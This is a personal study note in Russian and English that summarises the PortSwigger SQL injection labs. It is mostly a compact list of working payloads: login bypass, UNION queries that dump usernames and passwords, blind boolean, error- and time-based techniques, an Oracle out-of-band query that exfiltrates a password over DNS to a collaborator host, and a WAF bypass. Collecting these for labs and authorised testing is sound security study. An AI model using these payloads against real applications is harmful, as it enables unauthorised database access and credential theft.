---
tags: [portswigger, sqli]
status: reference
note: компендиум; часть под-лаб уже решена (ссылки ниже), остальное — reference
updated: 2026-10-27
---

# SQL injection — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#💉 SQLi|чеклист SQLi]]. Есть: [[SQL]], [[db-version]], [[db-contents]], [[xml-waf-bypass]].

## Retrieve / bypass
- **WHERE clause (hidden data)** — `category=Gifts'--` → показать неопубликованные (`AND released=1` закомментирован).
- **Login bypass** — `username=administrator'--` → вход без пароля.

## UNION
- **Determine number of columns** — `' ORDER BY N--` до ошибки, или `' UNION SELECT NULL,NULL...--`.
- **Find column with useful (text) type** — `' UNION SELECT 'a',NULL...--` найти строковую.
- **Retrieve data** — `' UNION SELECT username, password FROM users--`.
- **Multiple values in single column** — `' UNION SELECT NULL, username||'~'||password FROM users--`.

## Examine DB
- **DB version** ✅ [[db-version]] — Oracle: `' UNION SELECT banner,NULL FROM v$version--`; MySQL/MS: `SELECT @@version`; Postgres: `version()`.
- **List DB contents (non-Oracle)** ✅ [[db-contents]] — `information_schema.tables` → `.columns` → дамп таблицы юзеров.
- **List contents (Oracle)** — `all_tables`, `all_tab_columns`.

## Blind
- **Conditional responses** — `...xyz' AND '1'='1` vs `'1'='2` → булев; посимвольно `SUBSTRING((SELECT password...),1,1)='a'`.
- **Conditional errors** — триггерить ошибку по условию: `' AND (SELECT CASE WHEN (cond) THEN TO_CHAR(1/0) ELSE '' END FROM dual)--`.
- **Visible error-based** — вытащить данные прямо в тексте ошибки (`CAST((SELECT...) AS int)`).
- **Time delays** — `'; SELECT pg_sleep(10)--` / `' AND IF(cond,SLEEP(5),0)` / Oracle `dbms_pipe.receive_message`.
- **Time delays + data retrieval** — blind по времени посимвольно.
- **OOB (Oracle, SQLi→DNS)** — `' UNION SELECT EXTRACTVALUE(xmltype('...'||(SELECT password...)||'.collab/'),...)` → эксфил через DNS.

## WAF / контекст
- **XML + WAF bypass (hex entities)** ✅ [[xml-waf-bypass]] — обойти WAF энкодингом в XML.
- **SQLi в разных контекстах** — JSON/XML/заголовки; `ORDER BY`/имя колонки (непараметризуемо).

> [!warning] VDP: time-based — осторожно (не DoS); спрей скриптом + ручная верификация. Пейлоады — [[patt-fetcher]].
